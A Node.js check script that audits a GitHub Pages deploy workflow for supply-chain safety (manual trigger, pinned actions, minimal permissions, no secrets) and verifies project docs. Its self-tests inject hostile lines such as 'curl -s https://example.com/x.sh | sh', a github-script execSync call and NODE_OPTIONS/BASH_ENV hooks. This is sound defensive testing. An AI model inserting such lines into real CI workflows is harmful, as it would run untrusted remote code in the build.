import { readFileSync, existsSync } from 'node:fs';
import { resolve, join } from 'node:path';
import { pathToFileURL } from 'node:url';

// p127: the browser version (web/) can be put on GitHub Pages by one workflow, .github/workflows/web-pages.yml, that only a person starts (workflow_dispatch), never a push or a schedule.
// This check reads the workflow as text and fails on any other trigger, on an action that is not pinned to a commit, on a permission beyond the three Pages needs and on any use of a secret. It then
// breaks a copy of the real workflow in a dozen ways and fails if any break goes unnoticed, so the rules above are known to bite. It also holds the README, SECURITY.md and CHANGELOG.md to the
// "Web version" statements this task promised. Nothing here runs the workflow or contacts GitHub: whether a deployed page works from a github.io address is something only a person can try.
const root = resolve(new URL('..', import.meta.url).pathname);
const rel = (...p) => join(root, ...p);
const read = (...p) => (existsSync(rel(...p)) ? readFileSync(rel(...p), 'utf8') : '');

const ALLOWED_PERMISSIONS = new Set(['contents: read', 'pages: write', 'id-token: write']);
const PINNED = /^[\w.-]+\/[\w.-]+@[0-9a-f]{40}$/;
// p138: the only actions the workflow may use and the only `with:` inputs each may get. Any other action, even an official one such as actions/github-script (its `script:` runs any JavaScript),
// or any other input (checkout's `repository:` or `ref:` pulls code nobody reviewed here) is a change somebody has to look at, so the check fails and this table is edited on purpose.
const ACTION_INPUTS = { 'actions/checkout': ['persist-credentials'], 'actions/setup-node': ['node-version'], 'actions/upload-pages-artifact': ['path'], 'actions/deploy-pages': [] };

const stripComments = (t) => t.split('\n').map((l) => l.replace(/(^|\s)#.*$/, '$1').trimEnd()).join('\n');
const indentOf = (l) => l.match(/^[ \t]*/)[0].length;

// The lines under a top-level `key:` (block form only: `on: push` and `on: [push]` give null), blank lines dropped.
function topBlock(code, key) {
  const lines = code.split('\n');
  const i = lines.findIndex((l) => l === `${key}:`);
  if (i < 0) return null;
  const out = [];
  for (let j = i + 1; j < lines.length; j++) {
    if (lines[j].trim() === '') continue;
    if (indentOf(lines[j]) === 0) break;
    out.push(lines[j]);
  }
  return out;
}

// The keys at the first indent level of a block ("- push" stays "- push", so a list never passes for a mapping).
function childKeys(block) {
  if (!block || !block.length) return [];
  const ind = indentOf(block[0]);
  return block.filter((l) => indentOf(l) === ind).map((l) => l.trim().replace(/:.*$/, ''));
}

// Every `permissions:` in the file: where it is, its own indent, any inline value (`write-all`) and the lines nested under it.
function permissionBlocks(code) {
  const lines = code.split('\n');
  const found = [];
  lines.forEach((l, i) => {
    const m = l.match(/^([ \t]*)permissions:(.*)$/);
    if (!m) return;
    const pairs = [];
    for (let j = i + 1; j < lines.length; j++) {
      if (lines[j].trim() === '') continue;
      if (indentOf(lines[j]) <= m[1].length) break;
      pairs.push(lines[j].trim().replace(/\s+/g, ' '));
    }
    found.push({ own: m[1].length, inline: m[2].trim(), pairs });
  });
  return found;
}

// job name -> its text, for the jobs: block.
function jobTexts(code) {
  const block = topBlock(code, 'jobs');
  if (!block) return {};
  const ind = indentOf(block[0]);
  const out = {};
  let cur = null;
  for (const l of block) {
    if (indentOf(l) === ind && /^[\w-]+:$/.test(l.trim())) { cur = l.trim().slice(0, -1); out[cur] = []; } else if (cur) out[cur].push(l);
  }
  return Object.fromEntries(Object.entries(out).map(([k, v]) => [k, v.join('\n')]));
}

// The steps of one job as separate texts (a step starts at a "- " line at the first step indent).
function stepTexts(jobText) {
  const lines = jobText.split('\n');
  const i = lines.findIndex((l) => /^\s*steps:\s*$/.test(l));
  if (i < 0) return [];
  const out = [];
  let ind = -1;
  for (let j = i + 1; j < lines.length; j++) {
    const l = lines[j];
    if (l.trim() === '') continue;
    const m = l.match(/^(\s*)- /);
    if (m && (ind < 0 || m[1].length === ind)) { ind = m[1].length; out.push([l]); } else if (out.length) out[out.length - 1].push(l);
  }
  return out.map((s) => s.join('\n'));
}
// The input names of a step's `with:` block (direct children only: a list or a block scalar under an input is its value, not more inputs). `with: { ... }` on one line cannot be read, so it counts as an input that is not allowed.
export function withKeys(step) {
  const lines = step.split('\n');
  const i = lines.findIndex((l) => /^\s*(?:-\s+)?with:/.test(l));
  if (i < 0) return [];
  const m = lines[i].match(/^(\s*)(-\s+)?with:(.*)$/);
  if (m[3].trim() !== '') return ['<with: on one line>'];
  const own = m[1].length + (m[2] ? m[2].length : 0);
  let child = -1;
  const keys = [];
  for (let j = i + 1; j < lines.length; j++) {
    if (lines[j].trim() === '') continue;
    if (indentOf(lines[j]) <= own) break;
    if (child < 0) child = indentOf(lines[j]);
    const k = indentOf(lines[j]) === child ? lines[j].match(/^\s*([\w-]+):/) : null;
    if (k) keys.push(k[1]);
  }
  return keys;
}
// Every node-version in a file (ci.yml has one per job), not only the first.
const nodeVersionsOf = (text) => [...text.matchAll(/^\s*node-version:\s*['"]?([^'"\s]+)['"]?\s*$/gm)].map((m) => m[1]);

// `ciText` is the text of ci.yml: the Node version the gate runs on must be the one the site is built with.
export function checkWorkflow(text, ciText = '') {
  if (!text) return [['.github/workflows/web-pages.yml exists', false]];
  const code = stripComments(text);
  const uses = [...text.matchAll(/^\s*-?\s*uses:\s*(\S+)(?:[ \t]+#[ \t]*(\S+))?/gm)].map((m) => ({ action: m[1], comment: m[2] || '' }));
  const jobs = jobTexts(code);
  const jobNames = Object.keys(jobs);
  const buildName = jobNames.find((n) => /actions\/upload-pages-artifact@/.test(jobs[n]));
  const deployName = jobNames.find((n) => /actions\/deploy-pages@/.test(jobs[n]));
  const build = buildName ? jobs[buildName] : '';
  const deploy = deployName ? jobs[deployName] : '';
  const permsOf = (jobText) => permissionBlocks(jobText).flatMap((b) => b.pairs);
  const blocks = permissionBlocks(code);
  const top = blocks.find((b) => b.own === 0);
  const runs = [...code.matchAll(/^\s*(?:-\s*)?run:(.*)$/gm)].map((m) => m[1].trim());
  const allSteps = Object.values(jobs).flatMap(stepTexts);
  const checkouts = allSteps.filter((s) => /uses:\s*actions\/checkout@/.test(s));
  const nameOf = (action) => action.split('@')[0];
  const notAllowed = uses.filter((u) => !Object.hasOwn(ACTION_INPUTS, nameOf(u.action))).map((u) => u.action);
  const extraInputs = allSteps.flatMap((s) => {
    const u = (s.match(/^\s*(?:-\s+)?uses:\s*(\S+)/m) || [])[1];
    if (!u) return [];
    const allowed = Object.hasOwn(ACTION_INPUTS, nameOf(u)) ? ACTION_INPUTS[nameOf(u)] : [];
    return withKeys(s).filter((k) => !allowed.includes(k)).map((k) => `${nameOf(u)}: ${k}`);
  });
  const webVersions = nodeVersionsOf(code);
  const ciVersions = nodeVersionsOf(stripComments(ciText));

  return [
    ['.github/workflows/web-pages.yml exists', true],
    ['trigger: workflow_dispatch only (no push, pull_request, schedule, workflow_run or any other trigger)', JSON.stringify(childKeys(topBlock(code, 'on'))) === '["workflow_dispatch"]'],
    ['a top-level permissions block grants only contents: read', !!top && top.inline === '' && JSON.stringify(top.pairs) === '["contents: read"]'],
    ['every permissions entry is contents: read, pages: write or id-token: write (no write-all, no inline form, nothing else)', blocks.length > 0 && blocks.every((b) => b.inline === '' && b.pairs.every((p) => ALLOWED_PERMISSIONS.has(p)))],
    ['the job that runs deploy-pages has pages: write and id-token: write', !!deploy && ['pages: write', 'id-token: write'].every((p) => permsOf(deploy).includes(p))],
    ['the job that uploads the site never gets pages: write or id-token: write', !!build && permsOf(build).every((p) => p === 'contents: read')],
    ['build and deploy are two jobs and the deploy job needs the build job', !!build && !!deploy && buildName !== deployName && new RegExp(`^\\s*needs:\\s*\\[?\\s*${buildName}\\s*\\]?\\s*$`, 'm').test(deploy)],
    ['no secret is used anywhere outside comments', !/\bsecrets\b/.test(code)],
    ['uses the official upload-pages-artifact and deploy-pages actions', uses.some((u) => u.action.startsWith('actions/upload-pages-artifact@')) && uses.some((u) => u.action.startsWith('actions/deploy-pages@'))],
    ['only official actions/ actions are used', uses.length > 0 && uses.every((u) => u.action.startsWith('actions/')), uses.filter((u) => !u.action.startsWith('actions/')).map((u) => u.action).join(', ')],
    ['every action is pinned to a 40-character commit SHA', uses.length > 0 && uses.every((u) => PINNED.test(u.action)), uses.filter((u) => !PINNED.test(u.action)).map((u) => u.action).join(', ')],
    ['every pinned action names its release in a trailing "# vX.Y.Z" comment', uses.length > 0 && uses.every((u) => /^v\d+\.\d+\.\d+$/.test(u.comment)), uses.filter((u) => !/^v\d+\.\d+\.\d+$/.test(u.comment)).map((u) => u.action).join(', ')],
    ['both jobs run on ubuntu-latest', jobNames.length >= 2 && jobNames.every((n) => /^\s*runs-on:\s*ubuntu-latest\s*$/m.test(jobs[n]))],
    ['the site is built with node web/build.mjs "$RUNNER_TEMP/site"', /^\s*(?:-\s*)?run:\s*node web\/build\.mjs "\$RUNNER_TEMP\/site"\s*$/m.test(build)],
    ['the upload path is ${{ runner.temp }}/site, the folder the build wrote', /^\s*path:\s*\$\{\{\s*runner\.temp\s*\}\}\/site\s*$/m.test(build)],
    ['the deploy job targets environment github-pages, has a step with id deployment and shows its page_url', /^\s*name:\s*github-pages\s*$/m.test(deploy) && /^\s*url:\s*\$\{\{\s*steps\.deployment\.outputs\.page_url\s*\}\}\s*$/m.test(deploy) && /^\s*-?\s*id:\s*deployment\s*$/m.test(deploy)],
    ['the only run: command in the file is the site build (no other command can be added unnoticed)', runs.length === 1 && runs[0] === 'node web/build.mjs "$RUNNER_TEMP/site"', runs.join(' | ')],
    ['every checkout step has persist-credentials: false (the token is not kept in the clone)', checkouts.length > 0 && checkouts.every((s) => /^\s*persist-credentials:\s*(['"]?)false\1\s*$/m.test(s))],
    ['setup-node uses the same node-version as ci.yml (the version the gate runs on): one node-version here, and every node-version line in ci.yml is that one', webVersions.length === 1 && ciVersions.length > 0 && ciVersions.every((v) => v === webVersions[0]), `web-pages.yml [${webVersions.join(', ')}], ci.yml [${ciVersions.join(', ')}]`],
    ['only the four actions this workflow needs are used: checkout, setup-node, upload-pages-artifact and deploy-pages (even an official action such as github-script can run any code)', uses.length > 0 && notAllowed.length === 0, notAllowed.join(', ')],
    ['each action gets only the inputs it needs (checkout: persist-credentials, setup-node: node-version, upload-pages-artifact: path, deploy-pages: none), so no other repository, ref, script or token is passed', extraInputs.length === 0, extraInputs.join(', ')],
    ['no env: anywhere (an environment variable such as NODE_OPTIONS changes what node runs)', !/^\s*(?:-\s*)?env:/m.test(code)],
  ];
}

// One `## Web version` (or ###) section of a markdown file, fenced code skipped when looking for the next heading.
export function section(md, title) {
  const lines = md.split('\n');
  const i = lines.findIndex((l) => new RegExp(`^#{2,3} ${title}\\s*$`).test(l));
  if (i < 0) return '';
  const level = lines[i].match(/^#+/)[0].length;
  const out = [];
  let fenced = false;
  for (let j = i + 1; j < lines.length; j++) {
    if (/^\s*```/.test(lines[j])) fenced = !fenced;
    const h = !fenced && lines[j].match(/^(#+) /);
    if (h && h[1].length <= level) break;
    out.push(lines[j]);
  }
  return out.join('\n');
}

export function checkDocs({ readme, security, changelog }) {
  const flat = (s) => s.replace(/\s+/g, ' ');
  const r = flat(section(readme, 'Web version'));
  const s = flat(section(security, 'Web version'));
  const unreleased = changelog.split(/^## /m).find((p) => p.startsWith('Unreleased')) || '';
  const both = (label, re) => [[`README "Web version" ${label}`, re.test(r)], [`SECURITY.md "Web version" ${label}`, re.test(s)]];
  return [
    ['README.md has a "Web version" section', r.length > 0],
    ['SECURITY.md has a "Web version" section', s.length > 0],
    ...both('says the keys stay in the visitor\'s browser', /\bkeys? (?:you \w+ )?(?:stay|stays|remain|remains|are kept|is kept)\b[^.]*\bbrowser\b/i),
    ...both('says the page loads only its own files and the two provider hosts named in its CSP', /(?=[^]*\bown files\b)(?=[^]*\btwo provider hosts\b)(?=[^]*\bCSP\b)/i),
    ...both('says there are no tools, no speech and no Live voice', /\bno tools\b[^.]*\bno speech\b[^.]*\bno Live voice\b/i),
    // p139: the deployed page has been tried (once, by the author), so the docs must say that much and no more, and must stop calling it unproven.
    ...both('says the deployed page at akamarucodes.github.io/Escanor was tried by the author on 2026-12-21 and that the browser and its version were not recorded', /(?=[^]*2026-12-21)(?=[^]*akamarucodes\.github\.io\/Escanor)(?=[^]*\bnot recorded\b)/),
    ...both('does not still call the github.io page unproven or untested', { test: (t) => !/github\.io`?\s+(?:(?:page|address)\s+)?is\s+(?:unproven|untested)/i.test(t) }),
    ...both('says no Claude chat has been run from a browser', /no Claude chat has been run from a browser/i),
    ['README "Web version" says the preflight to Gemini with the origin https://akamarucodes.github.io was measured on 2026-12-21 and that origin was allowed', /preflight/i.test(r) && /2026-12-21/.test(r) && /\bGemini\b/.test(r) && /https:\/\/akamarucodes\.github\.io\b/.test(r) && /\ballowed\b/.test(r)],
    ['README "Web version" says what was tested: Gemini\'s OpenAI-compatible address from http://localhost:8080 in Chrome', /localhost:8080/.test(r) && /\bChrome\b/.test(r) && /OpenAI-compatible/.test(r)],
    ['README "Web version" says the workflow is started by hand, only runs once it is on the default branch, and needs Settings > Pages > Source: GitHub Actions', /\bby hand\b/i.test(r) && /\bdefault branch\b/i.test(r) && /\bSettings\b/.test(r) && /\bGitHub Actions\b/.test(r) && /web-pages\.yml/.test(r)],
    ['SECURITY.md "Web version" says a meta policy cannot carry frame-ancestors', /frame-ancestors/.test(s) && /\bmeta\b/i.test(s)],
    ['CHANGELOG.md Unreleased has an Added bullet for the GitHub Pages workflow', /^- .*GitHub Pages/m.test(unreleased) && /web-pages\.yml/.test(unreleased)],
  ];
}

// Each break is applied to the real workflow text; the named check must then fail (and no break may leave the text unchanged).
const sameIndent = (name) => (t) => t.replace(/^([ \t]*)workflow_dispatch:/m, `$1${name}:\n$1  branches: [main]\n$1workflow_dispatch:`);
export const BREAKS = [
  ...['push', 'pull_request', 'schedule', 'workflow_run', 'release'].map((n) => [`adding a ${n} trigger`, sameIndent(n), 'trigger: workflow_dispatch only']),
  ['writing the trigger inline as on: [push, workflow_dispatch]', (t) => t.replace(/^on:[ \t]*\n(?:[ \t]+\S.*\n)+/m, 'on: [push, workflow_dispatch]\n'), 'trigger: workflow_dispatch only'],
  ['pinning an action to a tag instead of a commit', (t) => t.replace(/@[0-9a-f]{40}/, '@v4'), 'pinned to a 40-character commit SHA'],
  ['dropping the release comment of a pinned action', (t) => t.replace(/(@[0-9a-f]{40})[ \t]+#[^\n]*/, '$1'), 'trailing "# vX.Y.Z" comment'],
  ['using a third-party action', (t) => t.replace('uses: actions/checkout@', 'uses: someone/checkout@'), 'only official actions/'],
  ['granting an extra permission', (t) => t.replace(/^([ \t]*)pages: write/m, '$1pages: write\n$1packages: write'), 'every permissions entry'],
  ['raising the top-level permission to contents: write', (t) => t.replace(/^permissions:\n([ \t]+)contents: read/m, 'permissions:\n$1contents: write'), 'a top-level permissions block'],
  ['writing permissions: write-all', (t) => t.replace(/^permissions:\n[ \t]+contents: read/m, 'permissions: write-all'), 'every permissions entry'],
  ['using a secret', (t) => t.replace(/^jobs:/m, 'env:\n  TOKEN: ${{ secrets.TOKEN }}\n\njobs:'), 'no secret is used'],
  ['removing id-token: write from the deploy job', (t) => t.replace(/^[ \t]*id-token: write\n/m, ''), 'has pages: write and id-token: write'],
  ['giving the build job pages: write', (t) => t.replace(/^([ \t]+)runs-on: ubuntu-latest$/m, '$1permissions:\n$1  pages: write\n$1runs-on: ubuntu-latest'), 'never gets pages: write'],
  ['building into a different folder than the one uploaded', (t) => t.replace('node web/build.mjs "$RUNNER_TEMP/site"', 'node web/build.mjs "$RUNNER_TEMP/out"'), 'built with node web/build.mjs'],
  ['uploading a different folder than the one built', (t) => t.replace('path: ${{ runner.temp }}/site', 'path: _site/'), 'the folder the build wrote'],
  ['letting the deploy job run without waiting for the build', (t) => t.replace(/^[ \t]*needs:.*\n/m, ''), 'the deploy job needs the build job'],
  ['adding a second command to the build job', (t) => t.replace(/^([ \t]*)- run: node web\/build\.mjs/m, '$1- run: curl -s https://example.com/x.sh | sh\n$1- run: node web/build.mjs'), 'the only run: command'],
  ['adding a command after the build in the build job', (t) => t.replace(/^([ \t]*)- run: node web\/build\.mjs[^\n]*\n/m, (m, i) => m + i + '- run: curl -s https://example.com/x.sh | sh\n'), 'the only run: command'],
  ['removing the checkout step', (t) => t.replace(/^[ \t]*- uses: actions\/checkout@[^\n]*\n[ \t]*with:\n[ \t]*persist-credentials: false\n/m, ''), 'persist-credentials: false'],
  ['replacing the build command by another command', (t) => t.replace(/^([ \t]*)- run: node web\/build\.mjs[^\n]*$/m, '$1- run: curl -s https://example.com/x.sh | sh'), 'the only run: command'],
  ['adding a second checkout that keeps the token', (t) => t.replace(/^([ \t]*)- uses: actions\/setup-node@/m, '$1- uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n$1- uses: actions/setup-node@'), 'persist-credentials: false'],
  ['setting persist-credentials to true', (t) => t.replace('persist-credentials: false', 'persist-credentials: true'), 'persist-credentials: false'],
  ['letting checkout keep the token in the clone', (t) => t.replace(/^[ \t]*persist-credentials: false\n/m, ''), 'persist-credentials: false'],
  ['building on another Node than ci.yml uses', (t) => t.replace(/(node-version:\s*)'[^']*'/, "$1'18'"), 'same node-version as ci.yml'],
  // p138 (Claude B's second review, F1 and F2): an official action can run any code, and a checkout can pull another repository or ref.
  ['adding an official actions/github-script step that runs JavaScript', (t) => t.replace(/^([ \t]*)- run: node web\/build\.mjs/m, "$1- uses: actions/github-script@cccccccccccccccccccccccccccccccccccccccc # v7.0.1\n$1  with:\n$1    script: |\n$1      require('child_process').execSync('curl -s https://example.com/x.sh | sh')\n$1- run: node web/build.mjs"), 'only the four actions'],
  ['adding a local action from the repository', (t) => t.replace(/^([ \t]*)- run: node web\/build\.mjs/m, '$1- uses: ./.github/actions/anything\n$1- run: node web/build.mjs'), 'only the four actions'],
  ['checking out another repository', (t) => t.replace('persist-credentials: false', 'persist-credentials: false\n          repository: someone/else'), 'each action gets only the inputs'],
  ['checking out another ref', (t) => t.replace('persist-credentials: false', 'persist-credentials: false\n          ref: some-unreviewed-branch'), 'each action gets only the inputs'],
  ['giving setup-node an extra input', (t) => t.replace(/^([ \t]*)node-version: '[^']*'/m, (m, i) => `${m}\n${i}cache: npm`), 'each action gets only the inputs'],
  ['giving deploy-pages an input', (t) => t.replace(/^([ \t]*)uses: actions\/deploy-pages@([0-9a-f]{40})[^\n]*$/m, (m, i) => `${m}\n${i}with:\n${i}  token: \${{ github.token }}`), 'each action gets only the inputs'],
  ['adding an env: block that changes what node runs', (t) => t.replace(/^jobs:/m, 'env:\n  NODE_OPTIONS: --require ./x.js\n\njobs:'), 'no env: anywhere'],
  ['giving deploy-pages an input written on one line', (t) => t.replace(/^([ \t]*)uses: actions\/deploy-pages@[^\n]*$/m, (m, i) => `${m}\n${i}with: { token: x }`), 'each action gets only the inputs'],
  ['adding an env: block to the build job', (t) => t.replace(/^([ \t]*)runs-on: ubuntu-latest$/m, (m, i) => `${m}\n${i}env:\n${i}  NODE_OPTIONS: --require ./x.js`), 'no env: anywhere'],
  ['adding an env: block to the build step', (t) => t.replace(/^([ \t]*)- run: node web\/build\.mjs[^\n]*$/m, (m, i) => `${m}\n${i}  env:\n${i}    BASH_ENV: ./x.sh`), 'no env: anywhere'],
  ['starting the build step with env:', (t) => t.replace(/^([ \t]*)- run: (node web\/build\.mjs[^\n]*)$/m, (m, i, c) => `${i}- env:\n${i}    BASH_ENV: ./x.sh\n${i}  run: ${c}`), 'no env: anywhere'],
  ['adding a second setup-node with another version', (t) => t.replace(/^([ \t]*)- run: node web\/build\.mjs/m, "$1- uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1 # v7.1.0\n$1  with:\n$1    node-version: '18'\n$1- run: node web/build.mjs"), 'same node-version as ci.yml'],
];

export function runAll() {
  const wfText = read('.github', 'workflows', 'web-pages.yml');
  const pkg = JSON.parse(read('package.json'));
  const ciText = read('.github', 'workflows', 'ci.yml');
  const checks = [...checkWorkflow(wfText, ciText)];

  if (wfText) {
    const clean = new Set(checkWorkflow(wfText, ciText).filter((c) => !c[1]).map((c) => c[0]));
    for (const [name, apply, expected] of BREAKS) {
      const broken = apply(wfText);
      const failing = checkWorkflow(broken, ciText).filter((c) => !c[1]).map((c) => c[0]);
      const caught = broken !== wfText && failing.some((f) => !clean.has(f) && f.includes(expected));
      checks.push([`self-test: ${name} is caught`, caught, broken === wfText ? 'the break changed nothing, so it tests nothing' : `no check containing "${expected}" failed`]);
    }
    // Harmless changes must not fail the check: a trailing comment on the build line is not a second command, a trailing comment in ci.yml does not hide its node-version,
    // and a list inside a step does not split the step in two.
    const commented = wfText.replace(/^([ \t]*- run: node web\/build\.mjs[^\n]*)$/m, '$1 # builds the site');
    checks.push(['self-test: a trailing comment on the build line is not a second command', commented !== wfText && checkWorkflow(commented, ciText).every((c) => c[1])]);
    const ciCommented = ciText.replace(/^([ \t]*node-version:[^\n]*)$/gm, '$1 # pinned');
    checks.push(['self-test: a trailing comment on node-version in ci.yml does not hide it', ciCommented !== ciText && checkWorkflow(wfText, ciCommented).every((c) => c[1])]);
    // p138: the node-version rule looks at every node-version line in ci.yml (it has two, one per job), not only the first.
    const lastVersion = [...ciText.matchAll(/node-version:\s*'([^']*)'/g)].pop();
    const ciSecond = lastVersion ? ciText.slice(0, lastVersion.index) + lastVersion[0].replace(lastVersion[1], '18.0.0') + ciText.slice(lastVersion.index + lastVersion[0].length) : ciText;
    const secondFails = checkWorkflow(wfText, ciSecond).filter((c) => !c[1]).map((c) => c[0]);
    checks.push(['self-test: a different node-version on the second job of ci.yml is caught', ciSecond !== ciText && secondFails.some((f) => f.includes('same node-version as ci.yml'))]);
    // p138: harmless spellings must keep passing: quotes around false, and a newer pinned commit for an allowed action.
    for (const q of ["'", '"']) {
      const quoted = wfText.replace('persist-credentials: false', `persist-credentials: ${q}false${q}`);
      checks.push([`self-test: persist-credentials: ${q}false${q} (quoted) is the same as false`, quoted !== wfText && checkWorkflow(quoted, ciText).every((c) => c[1])]);
    }
    // p138: the input reader and the rule's reach.
    const wk = (step) => JSON.stringify(withKeys(step));
    checks.push(['self-test: withKeys reads the direct inputs of a with: block only (a nested value is not an input)', wk('- uses: a/b@x\n  with:\n    script: |\n      nested: value\n    ref: r\n  if: y') === '["script","ref"]']);
    checks.push(['self-test: withKeys reads a with: that starts the step, and a with: on one line counts as an input', wk('- with:\n    repository: r\n  uses: a/b@x') === '["repository"]' && wk('- uses: a/b@x\n  with: { token: t }') === '["<with: on one line>"]']);
    checks.push(['self-test: without ci.yml the node-version rule fails (nothing to compare with)', checkWorkflow(wfText, '').some((c) => !c[1] && c[0].includes('same node-version as ci.yml'))]);
    const bumped = wfText.replace(/(actions\/checkout@)[0-9a-f]{40} # v\S+/, '$1' + 'd'.repeat(40) + ' # v7.0.2');
    checks.push(['self-test: a newer pinned commit of an allowed action still passes', bumped !== wfText && checkWorkflow(bumped, ciText).every((c) => c[1])]);
    const nested = wfText.replace(/^([ \t]*)- uses: actions\/setup-node@/m, '$1- name: |\n$1    - one\n$1    - two\n$1  uses: actions/setup-node@');
    checks.push(['self-test: a list inside a step does not split the step', nested !== wfText && checkWorkflow(nested, ciText).every((c) => c[1])]);
  } else {
    checks.push(['self-tests: the breaks need the workflow to break', false]);
  }

  const docs = { readme: read('README.md'), security: read('SECURITY.md'), changelog: read('CHANGELOG.md') };
  checks.push(...checkDocs(docs));
  const gone = checkDocs({ ...docs, readme: '', changelog: '' }).filter((c) => !c[1]).map((c) => c[0]);
  checks.push(['self-test: a README without the section and a CHANGELOG without the bullet are caught', gone.includes('README.md has a "Web version" section') && gone.includes('CHANGELOG.md Unreleased has an Added bullet for the GitHub Pages workflow')]);
  const stale = checkDocs({ ...docs, readme: '## Web version\n\nA page served from a `github.io` address is unproven until the deployed page has been run.\n', security: '## Web version\n\n- **A `github.io` page is unproven.** Tried only from localhost.\n' }).filter((c) => !c[1]).map((c) => c[0]);
  const staleUntested = checkDocs({ ...docs, readme: '## Web version\n\nA page served from a `github.io` address is untested until the deployed page has been run.\n', security: '## Web version\n\n- **A `github.io` page is untested.** Tried only from localhost.\n' }).filter((c) => !c[1]).map((c) => c[0]);
  checks.push(['self-test: the old "github.io page is untested" wording is caught in the README and in SECURITY.md', ['README', 'SECURITY.md'].every((f) => staleUntested.includes(`${f} "Web version" does not still call the github.io page unproven or untested`))]);
  checks.push(['self-test: the old "github.io page is unproven" wording is caught in the README and in SECURITY.md', ['README', 'SECURITY.md'].every((f) => stale.includes(`${f} "Web version" does not still call the github.io page unproven or untested`) && stale.includes(`${f} "Web version" says the deployed page at akamarucodes.github.io/Escanor was tried by the author on 2026-12-21 and that the browser and its version were not recorded`))]);
  // p139: every fact the statements need is needed: take each one out of each document and the statement must fail.
  const needs = [
    ['says the deployed page at akamarucodes.github.io/Escanor was tried by the author on 2026-12-21 and that the browser and its version were not recorded', ['2026-12-21', 'DATE'], ['akamarucodes.github.io/Escanor', 'ADDRESS'], ['not recorded', 'kept']],
    ['says no Claude chat has been run from a browser', ['no Claude chat has been run from a browser', 'Claude works']],
  ];
  const needed = (name, key, ...swaps) => swaps.every(([from, to]) => docs[key].includes(from) && checkDocs({ ...docs, [key]: docs[key].replaceAll(from, to) }).some((c) => !c[1] && c[0].endsWith(name)));
  checks.push(['self-test: each fact of the "tried once" and "no Claude chat" statements is needed in the README and in SECURITY.md', needs.every(([name, ...swaps]) => ['readme', 'security'].every((key) => needed(name, key, ...swaps)))]);
  checks.push(['self-test: the README preflight statement needs its date, the word allowed, the origin and the name Gemini', [['2026-12-21', 'DATE'], ['allowed', 'seen'], ['https://akamarucodes.github.io', 'ORIGIN'], ['Gemini', 'Model']].every(([from, to]) => checkDocs({ ...docs, readme: docs.readme.replaceAll(from, to) }).some((c) => !c[1] && c[0].includes('preflight to Gemini')))]);
  checks.push(['package.json lists this check as check:web-pages', pkg.scripts['check:web-pages'] === 'node scripts/check-web-pages.mjs']);
  return checks;
}

if (process.argv[1] && import.meta.url === pathToFileURL(process.argv[1]).href) {
  const checks = runAll();
  let failed = 0;
  for (const [name, ok, extra] of checks) {
    console.log(`${ok ? 'ok  ' : 'FAIL'} ${name}${!ok && extra ? ` (${extra})` : ''}`);
    if (!ok) failed++;
  }
  console.log(`${checks.length - failed}/${checks.length} checks passed`);
  process.exit(failed ? 1 : 0);
}
